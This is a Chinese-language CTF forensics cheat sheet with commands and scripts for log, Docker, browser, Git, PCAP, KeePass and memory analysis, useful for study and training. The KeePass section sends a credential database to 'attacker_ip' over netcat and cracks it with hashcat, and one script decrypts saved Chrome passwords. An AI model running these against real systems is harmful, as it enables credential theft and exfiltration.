# CTF Forensics - Linux 与应用取证

## 目录
- [日志分析](#log-analysis)
- [Linux 攻击链取证](#linux-attack-chain-forensics)
- [Docker 镜像取证 (Pragyan 2026)](#docker-image-forensics-pragyan-2026)
- [浏览器凭据解密](#browser-credential-decryption)
- [Firefox 浏览器历史 (places.sqlite)](#firefox-browser-history-placessqlite)
- [从 PCAP 提取 USB 音频](#usb-audio-extraction-from-pcap)
- [TFTP Netascii 解码](#tftp-netascii-decoding)
- [通过弱 RSA 解密 TLS 流量](#tls-traffic-decryption-via-weak-rsa)
- [ROT18 解码](#rot18-decoding)
- [常见编码](#common-encodings)
- [Git 目录恢复 (UTCTF 2024)](#git-directory-recovery-utctf-2024)
- [KeePass 数据库提取与破解 (H7CTF 2025)](#keepass-database-extraction-and-cracking-h7ctf-2025)
- [利用 Git Reflog 和 fsck 恢复压缩提交 (BearCatCTF 2026)](#git-reflog-and-fsck-for-squashed-commit-recovery-bearcatctf-2026)
- [浏览器痕迹分析](#browser-artifact-analysis)
  - [Chrome/Chromium](#chromechromium)
  - [Firefox](#firefox)
- [通过字节暴力破解修复损坏的 Git blob (CSAW CTF 2015)](#corrupted-git-blob-repair-via-byte-brute-force-csaw-ctf-2015)
- [VBA 宏取证 - 从 Excel 单元格数据到 ELF 二进制 (Sharif CTF 2016)](#vba-macro-forensics---excel-cell-data-to-elf-binary-sharif-ctf-2016)
- [以太坊 / 区块链交易追踪 (Defenit CTF 2020)](#ethereum--blockchain-transaction-tracing-defenit-ctf-2020)
- [通过 pyrasite 进行 Python 内存源码恢复 (Insomni'hack 2017)](#python-in-memory-source-recovery-via-pyrasite-insomnihack-2017)

---

## 日志分析

```bash
# Search for flag fragments
grep -iE "(flag|part|piece|fragment)" server.log

# Reconstruct fragmented flags
grep "FLAGPART" server.log | sed 's/.*FLAGPART: //' | uniq | tr -d '\n'

# Find anomalies
sort logfile.log | uniq -c | sort -rn | head
```

---

## Linux 攻击链取证

**模式（Making the Naughty List）：** 从日志 + PCAP + 恶意软件还原完整攻击时间线。

**证据来源：**
```bash
# SSH session commands
grep -A2 "session opened" /var/log/auth.log

# User command history
cat /home/*/.bash_history

# Downloaded malware
find /usr/bin -newer /var/log/auth.log -name "ms*"

# Network exfiltration
tshark -r capture.pcap -Y "tftp" -T fields -e tftp.source_file
```

**常见恶意软件模式：** AES-ECB 加密 + 使用同一密钥进行 XOR，保存为 .enc

---

## Docker 镜像取证 (Pragyan 2026)

**模式（Plumbing）：** 敏感数据在 Docker 构建期间泄漏，但在后续层中被清理。

**关键洞察：** Docker 镜像配置 JSON（`blobs/sha256/<config_hash>`）会将所有 `RUN` 命令永久保留在 `history` 数组中，无论之后是否清理。

```bash
tar xf app.tar
# Find config blob (not layer blobs)
python3 -m json.tool blobs/sha256/<config_hash> | grep -A2 "created_by"
# Look for RUN commands with flag data, passwords, secrets
```

**分析步骤：**
1. 提取 Docker 镜像 tar：`tar xf app.tar`
2. 读取 `manifest.json` 以找到配置 blob 哈希
3. 解析配置 blob JSON 中的 `history[].created_by` 条目
4. 每个条目显示实际执行过的 Dockerfile 命令
5. 在任何 `RUN` 命令中回显、写入或处理的密钥都会保留在历史中
6. 即使后续层执行 `rm -f secret.txt`，`RUN echo "flag{...}" > secret.txt` 仍然可见

---

## 浏览器凭据解密

**Chrome/Edge Login Data 解密（需要 master_key.txt）：**
```python
from Crypto.Cipher import AES
import sqlite3, json, base64

# Load master key (from Local State file, DPAPI-protected)
with open('master_key.txt', 'rb') as f:
    master_key = f.read()

conn = sqlite3.connect('Login Data')
cursor = conn.cursor()
cursor.execute('SELECT origin_url, username_value, password_value FROM logins')
for url, user, encrypted_pw in cursor.fetchall():
    # v10/v11 prefix = AES-GCM encrypted
    nonce = encrypted_pw[3:15]
    ciphertext = encrypted_pw[15:-16]
    tag = encrypted_pw[-16:]
    cipher = AES.new(master_key, AES.MODE_GCM, nonce=nonce)
    password = cipher.decrypt_and_verify(ciphertext, tag)
    print(f"{url}: {user}:{password.decode()}")
```

**从 Local State 提取主密钥：**
```python
import json, base64
with open('Local State', 'r') as f:
    local_state = json.load(f)
encrypted_key = base64.b64decode(local_state['os_crypt']['encrypted_key'])
# Remove DPAPI prefix (5 bytes "DPAPI")
encrypted_key = encrypted_key[5:]
# On Windows: CryptUnprotectData to get master_key
# In CTF: master_key may be provided separately
```

---

## Firefox 浏览器历史 (places.sqlite)

**模式（Browser Wowser）：** flag 隐藏在浏览器历史 URL 中。

```bash
# Quick method
strings places.sqlite | grep -i "flag\|MetaCTF"

# Proper forensic method
sqlite3 places.sqlite "SELECT url FROM moz_places WHERE url LIKE '%flag%'"
```

**关键表：** `moz_places`（URL）、`moz_bookmarks`、`moz_cookies`

---

## 从 PCAP 提取 USB 音频

**模式（Talk To Me）：** USB 等时传输包含音频数据。

**提取流程：**
```bash
# Export ISO data with tshark
tshark -r capture.pcap -T fields -e usb.iso.data > audio_data.txt

# Convert to raw audio and import into Audacity
# Settings: signed 16-bit PCM, mono, appropriate sample rate
# Listen for spoken flag characters
```

**识别：** USB 传输类型 URB_ISOCHRONOUS = 实时音频/视频

---

## TFTP Netascii 解码

**问题：** TFTP netascii 模式会破坏二进制传输；Wireshark 不会自动解码。

**修复导出的文件：**
```python
# Replace netascii sequences:
# 0d 0a → 0a (CRLF → LF)
# 0d 00 → 0d (escaped CR)
with open('file_raw', 'rb') as f:
    data = f.read()
data = data.replace(b'\r\n', b'\n').replace(b'\r\x00', b'\r')
with open('file_fixed', 'wb') as f:
    f.write(data)
```

---

## 通过弱 RSA 解密 TLS 流量

**模式（Tampered Seal）：** 使用 `TLS_RSA_WITH_AES_256_CBC_SHA` 的 TLS 1.2（无 PFS）。

**攻击流程：**
1. 从 Server Hello 数据包中提取服务器证书（Export Packet Bytes -> `public.der`）
2. 获取模数：`openssl x509 -in public.der -inform DER -noout -modulus`
3. 分解弱模数（dCode、factordb.com、yafu）
4. 生成私钥：`rsatool -p P -q Q -o private.pem`
5. 添加到 Wireshark：Edit -> Preferences -> TLS -> RSA keys list

**解密之后：**
- 跟踪 TLS 流以查看 HTTP 流量
- 导出对象（File -> Export Objects -> HTTP）
- 查找下载的可执行文件、API 调用

---

## ROT18 解码

字母 ROT13 + 数字 ROT5。多阶段取证中常见的最后一层：
```python
def rot18(text):
    result = []
    for c in text:
        if c.isalpha():
            base = ord('a') if c.islower() else ord('A')
            result.append(chr((ord(c) - base + 13) % 26 + base))
        elif c.isdigit():
            result.append(str((int(c) + 5) % 10))
        else:
            result.append(c)
    return ''.join(result)
```

---

## 常见编码

```bash
echo "base64string" | base64 -d
echo "hexstring" | xxd -r -p
# ROT13: tr 'A-Za-z' 'N-ZA-Mn-za-m'
```

---

## Git 目录恢复 (UTCTF 2024)

```bash
# Exposed .git directory on web server
gitdumper.sh https://target/.git/ /tmp/repo

# Check reflog for old commits with secrets
cat .git/logs/HEAD
# Download objects from .git/objects/XX/YYYY, decompress with zlib
```

**工具：** 来自 internetwache/GitTools 的 `gitdumper.sh` 最为可靠。

---

## KeePass 数据库提取与破解 (H7CTF 2025)

**模式（Moby Dock）：** 在失陷系统上发现的 KeePass 数据库（`.kdbx`）包含用于横向移动的 SSH 密钥或凭据。

**从远程系统传输：**
```bash
# On target: base64 encode and send via netcat
base64 .system.kdbx | nc attacker_ip 4444

# On attacker: receive and decode
nc -lvnp 4444 > kdbx.b64 && base64 -d kdbx.b64 > system.kdbx
```

**破解 KeePass v4 数据库：**
```bash
# Standard keepass2john (KeePass v3 only)
keepass2john system.kdbx > hash.txt

# For KeePass v4 (KDBX 4.x with Argon2): use custom fork (no Makefile; Python and Perl scripts only)
git clone https://github.com/ivanmrsulja/keepass2john.git
python3 keepass2john/keepass2john.py system.kdbx > hash.txt
# Perl alternative: perl keepass2john/keepass2john.pl system.kdbx > hash.txt

# Alternative: keepass4brute (direct brute-force)
python3 keepass4brute.py -d wordlist.txt system.kdbx
```

**根据题目上下文生成字典：**
```bash
# Generate wordlist from related website content
cewl http://target:8080 -d 2 -m 5 -w cewl_words.txt

# Add theme-related keywords manually
echo -e "expectopatronum\nharrypotter\nalohomora" >> cewl_words.txt

# Crack with hashcat (Argon2 = mode 13400)
hashcat -m 13400 hash.txt cewl_words.txt
```

**破解后 — 提取凭据：**
1. 使用恢复的密码在 KeePassXC 中打开 `.kdbx`
2. 检查所有条目中的 SSH 私钥、密码、API 令牌
3. SSH 密钥通常存储在 "Notes" 或 "Advanced" 附件字段中

**关键洞察：** 标准 `keepass2john` 不支持使用 Argon2 密钥派生的 KeePass v4（KDBX 4.x）数据库。使用 `ivanmrsulja/keepass2john` 分支或 `keepass4brute` 以支持 v4。使用 `cewl` 针对相关 Web 服务生成上下文感知的字典。

---

## 利用 Git Reflog 和 fsck 恢复压缩提交 (BearCatCTF 2026)

**模式（Poem About Pirates）：** 历史记录看起来很干净的 Git 仓库，数据被覆盖且历史通过 `git rebase --squash` 被重写。原始提交以孤立对象的形式保留下来。

**恢复步骤：**
```bash
# Check reflog for rebase/squash operations
git reflog --all

# Find orphaned (unreachable) commits
git fsck --unreachable --no-reflogs

# Inspect each unreachable commit
git show <commit-hash>
git diff <commit-hash>^ <commit-hash>

# Extract specific file version from orphaned commit
git show <commit-hash>:path/to/file
```

**关键洞察：** `git rebase --squash` 会从分支历史中移除提交，但不会删除底层对象。在垃圾回收（`git gc`）运行之前，它们作为不可达对象保留。即使执行了 `git gc`，比过期期限（默认 2 周）更年轻的对象仍会存活。在调查 git 仓库中的隐藏数据时，始终检查 `git reflog` 和 `git fsck --unreachable`。

**检测：** 历史异常干净的 Git 仓库（单个提交，或 squash-merge 提交）。题目提到 "rewrite"、"rebase"、"squash" 或 "clean history"。

---

## 浏览器痕迹分析

### Chrome/Chromium

```bash
# Default profile locations
# Linux: ~/.config/google-chrome/Default/
# macOS: ~/Library/Application Support/Google/Chrome/Default/
# Windows: %LOCALAPPDATA%\Google\Chrome\User Data\Default\

# History (SQLite)
sqlite3 "History" "SELECT url, title, datetime(last_visit_time/1000000-11644473600,'unixepoch') FROM urls ORDER BY last_visit_time DESC LIMIT 50;"

# Downloads
sqlite3 "History" "SELECT target_path, tab_url, datetime(start_time/1000000-11644473600,'unixepoch') FROM downloads;"

# Cookies (encrypted on modern Chrome — need DPAPI/keychain key)
sqlite3 "Cookies" "SELECT host_key, name, datetime(expires_utc/1000000-11644473600,'unixepoch') FROM cookies;"

# Login Data (passwords — encrypted)
sqlite3 "Login Data" "SELECT origin_url, username_value FROM logins;"

# Bookmarks (JSON)
cat Bookmarks | python3 -m json.tool | grep -A2 '"url"'

# Local Storage / IndexedDB — LevelDB format
# Use leveldb-dump or strings on LevelDB files
strings "Local Storage/leveldb/"*.ldb | grep -i flag
```

### Firefox

```bash
# Profile location: ~/.mozilla/firefox/*.default-release/
# Find profile
ls ~/.mozilla/firefox/ | grep default

# History + bookmarks (places.sqlite)
sqlite3 places.sqlite "SELECT url, title, datetime(last_visit_date/1000000,'unixepoch') FROM moz_places WHERE last_visit_date IS NOT NULL ORDER BY last_visit_date DESC LIMIT 50;"

# Form history
sqlite3 formhistory.sqlite "SELECT fieldname, value FROM moz_formhistory;"

# Saved passwords (requires key4.db + logins.json)
# Use firefox_decrypt: python3 firefox_decrypt.py ~/.mozilla/firefox/PROFILE/

# Session restore (previous tabs)
python3 -c "
import json, lz4.block
with open('sessionstore-backups/recovery.jsonlz4','rb') as f:
    f.read(8)  # skip magic
    data = json.loads(lz4.block.decompress(f.read()))
    for w in data['windows']:
        for t in w['tabs']:
            print(t['entries'][-1]['url'])
"
```

**关键洞察：** 浏览器痕迹是使用非标准时间戳格式的 SQLite 数据库。Chrome 使用 WebKit 纪元（自 1601-01-01 起的微秒数），Firefox 使用微秒级 Unix 纪元。始终检查 History、Cookies、Login Data、Local Storage 和会话恢复文件。对于加密的密码，需要主密钥（Windows 上为 DPAPI，macOS 上为 keychain，Firefox 上为 key4.db）。

---

## 通过字节暴力破解修复损坏的 Git blob (CSAW CTF 2015)

**模式（sharpturn）：** 包含损坏 blob 对象的 Git 仓库。由于 git 通过 SHA-1 哈希识别对象，单字节损坏就会改变哈希，使对象不可读。通过暴力尝试每个字节位置直到 `git hash-object` 产生预期哈希来修复。

```python
import subprocess, shutil

def repair_blob(filepath, target_hash):
    """Brute-force single-byte corruption in a git blob."""
    with open(filepath, 'rb') as f:
        data = bytearray(f.read())

    for pos in range(len(data)):
        original = data[pos]
        for val in range(256):
            if val == original:
                continue
            data[pos] = val
            with open(filepath, 'wb') as f:
                f.write(data)
            result = subprocess.run(
                ['git', 'hash-object', filepath],
                capture_output=True, text=True
            )
            if result.stdout.strip() == target_hash:
                print(f"Fixed byte {pos}: 0x{original:02x} -> 0x{val:02x}")
                return True
            data[pos] = original

    with open(filepath, 'wb') as f:
        f.write(data)
    return False
```

**流程：**
1. 使用 `git fsck` 识别损坏的对象及其预期哈希
2. 在 `.git/objects/` 中定位损坏的 blob 文件
3. 使用 `python3 -c "import zlib; print(zlib.decompress(open('blob','rb').read()))"` 解压
4. 暴力尝试每个字节位置（256 个值 * file_size 次尝试）
5. 用 `git hash-object` 验证是否匹配预期哈希

**关键洞察：** Git 的内容寻址存储意味着即使 blob 已损坏，也能从提交树中得知预期的 SHA-1 哈希。单字节损坏可在几秒内暴力破解。对于多字节损坏，可结合上下文知识（例如源代码必须能编译、数值常量必须有效）。

---

## VBA 宏取证 - 从 Excel 单元格数据到 ELF 二进制 (Sharif CTF 2016)

Excel 电子表格以数值单元格值隐藏了完整的可执行文件。VBA（Visual Basic for Applications）宏通过 `CByte((cell_value - 78) / 3)` 转换每个单元格并写入字节，生成 ELF（Executable and Linkable Format）二进制。安全分析：导出为 CSV，在 Python 中重新实现转换。

```python
import csv
with open('data.csv') as f, open('binary', 'wb') as out:
    for row in csv.reader(f):
        for cell in row:
            if cell.strip():
                out.write(bytes([int((int(cell) - 78) / 3)]))
```

**关键洞察：** 通过电子表格单元格值进行算术变换来投递恶意软件。始终在 Python 中重新实现 VBA 宏逻辑，而不是执行宏。检查 `olevba` 输出以提取变换公式。

**检测：** 单元格中包含大数字的 Excel 文件，VBA 宏包含 `CByte`/`Chr`/`Write` 操作。

---

## 以太坊 / 区块链交易追踪 (Defenit CTF 2020)

通过分析链上交易模式，追踪经过 tumbler/mixer 服务的加密货币。

```python
import requests
from collections import defaultdict

def trace_ethereum_transactions(address, api_key, depth=3):
    """Trace ETH transactions through tumbler hops"""
    url = f"https://api.etherscan.io/api?module=account&action=txlist&address={address}&apikey={api_key}"
    r = requests.get(url)
    txs = r.json()["result"]

    graph = defaultdict(list)
    for tx in txs:
        graph[tx["from"]].append({
            "to": tx["to"],
            "value": int(tx["value"]) / 1e18,  # Wei to ETH
            "timestamp": int(tx["timeStamp"])
        })

    # Heuristics for tumbler detection:
    # 1. Amount correlation: input ~= output (minus fee)
    # 2. Timing: outputs follow inputs within minutes/hours
    # 3. Fan-out pattern: one input splits to many outputs
    # 4. Round amounts: tumblers often use round ETH values

    # Filter by transaction count (skip high-volume faucets/exchanges)
    suspicious = {addr: txs for addr, txs in graph.items()
                  if 5 < len(txs) < 100}  # Not faucet, not end-user

    return suspicious

# Tools for blockchain forensics:
# - Etherscan API: transaction history, internal transactions
# - Blockchair: multi-chain explorer (BTC, ETH, etc.)
# - Chainalysis Reactor: commercial but referenced in CTFs
# - breadcrumbs.app: free transaction visualization
```

**关键洞察：** 区块链 tumbler 会混淆交易轨迹，但会留下统计模式。通过关联输入/输出金额（扣除手续费）、时间窗口和中间钱包交易计数进行追踪。交易数为 10-50 的钱包可能是中间钱包；1000+ 的则是交易所/水龙头，应忽略。

---

## 通过 pyrasite 进行 Python 内存源码恢复 (Insomni'hack 2017)

当 Python 进程的源文件已被删除但进程仍在运行时，使用 `pyrasite-shell` 附加到该进程并从内存中反编译代码对象。

```bash
# 1. Find the running Python process
pgrep -f "python"

# 2. Attach with pyrasite (requires ptrace permissions)
pyrasite-shell <PID>

# 3. Inside the pyrasite shell, enumerate and decompile functions:
# uncompyle6.main exposes decompile()/decompile_file()/main() (no `uncompyle` entry point);
# Py3 functions carry __code__, and uncompyle6 only supports <= 3.8 bytecode.
import sys, uncompyle6
# List all global variables and functions
for name, obj in list(globals().items()):
    if hasattr(obj, '__code__'):
        print(f"\n=== {name} ===")
        uncompyle6.main.decompile(obj.__code__, sys.version_info[:3], sys.stdout)

# 4. Also check for variables containing secrets
print(globals())  # May contain flags, keys, etc.
```

**关键洞察：** `pyrasite` 通过 `ptrace` 将 Python shell 注入到运行中的进程。即使源文件被删除，所有代码对象和全局变量仍保留在内存中。`uncompyle6` 可将 `__code__` 对象反编译回可读的 Python 源码（调用 `uncompyle6.main.decompile(code_obj, sys.version_info[:3], out)`；根据 3.9.3 源码为 `decompile(co, bytecode_version, out)`）。对于 Python 3.9+ 进程，请改用 [`pycdc`](https://github.com/zrax/pycdc)（`pycdc` 处理 `.pyc` 文件 — 先用 `marshal.dump` 将代码对象写入磁盘）。

**检测：** 题目提供对运行中系统的访问，其中 Python 进程处于活动状态但 `.py` 源文件已被删除。`ls -l /proc/<PID>/exe` 显示 Python 解释器；`/proc/<PID>/fd/` 可能仍引用已删除的文件。检查 `ptrace` 权限（`/proc/sys/kernel/yama/ptrace_scope`）。
